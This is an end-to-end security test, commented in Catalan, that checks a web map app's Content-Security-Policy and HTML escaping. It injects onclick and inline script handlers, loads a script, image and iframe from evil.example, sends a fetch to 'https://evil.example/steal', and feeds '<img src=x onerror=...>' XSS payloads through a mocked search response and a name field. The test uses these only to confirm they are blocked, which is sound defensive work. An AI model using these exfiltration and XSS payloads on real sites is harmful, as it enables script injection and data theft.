// Comprova que la Content-Security-Policy bloqueja de debò el que faria un atacant (XSS, exfiltració).
// Ús: npm run build && node e2e/security.mjs
import { start } from './helpers.mjs';
const { page, check, finish, errors } = await start();
await page.goto('http://localhost:4173/');
await page.waitForSelector('[data-testid=new-plan]');

check(await page.evaluate(() => !!document.querySelector('meta[http-equiv="Content-Security-Policy"]')), 'La pàgina porta la Content-Security-Policy');

const r = await page.evaluate(async () => {
  const seen = [];
  addEventListener('securitypolicyviolation', (e) => seen.push(e.violatedDirective));
  const out = {};
  // (eval() no es pot provar des d'aquí: page.evaluate va per CDP, que no passa pel filtre de la pàgina.
  //  La CSP no porta 'unsafe-eval' i src/security.test.ts ho vigila.)
  const div = document.createElement('div');
  div.setAttribute('onclick', 'window.__pwned = 1');
  document.body.appendChild(div);
  div.click();
  out.handler = window.__pwned ? 'executat' : 'bloquejat';
  const inline = document.createElement('script');
  inline.textContent = 'window.__pwned2 = 1';
  document.head.appendChild(inline);
  out.inline = window.__pwned2 ? 'executat' : 'bloquejat';
  const ext = document.createElement('script');
  ext.src = 'https://evil.example/x.js';
  document.head.appendChild(ext);
  try {
    await fetch('https://evil.example/steal?d=' + encodeURIComponent('plànol'));
    out.fetch = 'permès';
  } catch {
    out.fetch = 'bloquejat';
  }
  const img = new Image();
  img.src = 'https://evil.example/pixel.png';
  const frame = document.createElement('iframe');
  frame.src = 'https://evil.example/';
  document.body.appendChild(frame);
  await new Promise((res) => setTimeout(res, 400));
  out.seen = [...new Set(seen)];
  return out;
});
check(r.handler === 'bloquejat', 'Un manejador onclick injectat no s\'executa', r.handler);
check(r.inline === 'bloquejat', 'Un <script> en línia injectat no s\'executa', r.inline);
check(r.fetch === 'bloquejat', 'No es poden enviar dades a un servidor desconegut (fetch)', r.fetch);
for (const d of ['script-src-attr', 'script-src-elem', 'connect-src', 'img-src', 'default-src'])
  check(r.seen.some((s) => s.startsWith(d) || (d === 'default-src' && s === 'frame-src')), `El navegador ha tallat la directiva ${d === 'default-src' ? 'frame-src/default-src (iframe)' : d}`, r.seen.join(', '));

// Una resposta hostil de Nominatim i un nom amb HTML es mostren com a text, mai s'interpreten
await page.route(/nominatim\.openstreetmap\.org/, (route) =>
  route.fulfill({
    status: 200,
    contentType: 'application/json',
    headers: { 'access-control-allow-origin': '*' },
    body: JSON.stringify([
      { name: '<b id="boom">Parc</b>', display_name: '<img src=x onerror="window.__xss=1">, Barcelona', lat: '41.38', lon: '2.18', boundingbox: ['41.37', '41.39', '2.17', '2.19'] },
      { name: 'NaN', display_name: 'Trencat', lat: 'abc', lon: '2.18' },
    ]),
  }),
);
await page.click('[data-testid=new-plan]').catch(() => {});
await page.waitForSelector('.map.leaflet-container');
await page.fill('input[type=search]', 'qualsevol cosa');
await page.keyboard.press('Enter');
await page.waitForSelector('.hits button');
check((await page.locator('.hits button').count()) === 1, 'Un resultat amb coordenades invàlides es descarta', `${await page.locator('.hits button').count()} resultat(s)`);
check((await page.locator('.hits #boom, .hits img').count()) === 0, 'El HTML d\'una resposta de cerca no es converteix en elements');
check((await page.locator('.hits button').first().textContent()).includes('<b id="boom">'), 'Es veu com a text literal');
await page.fill('.dock input.name', '<img src=x onerror="window.__xss=1"><b id="b2">x</b>');
await page.waitForTimeout(300);
check((await page.locator('img[src="x"], #b2').count()) === 0, 'Un nom de plànol amb HTML no crea elements');
check(!(await page.evaluate(() => window.__xss)), 'Cap codi injectat s\'ha executat');

errors.length = 0; // les violacions d'aquesta prova són les esperades
await finish();
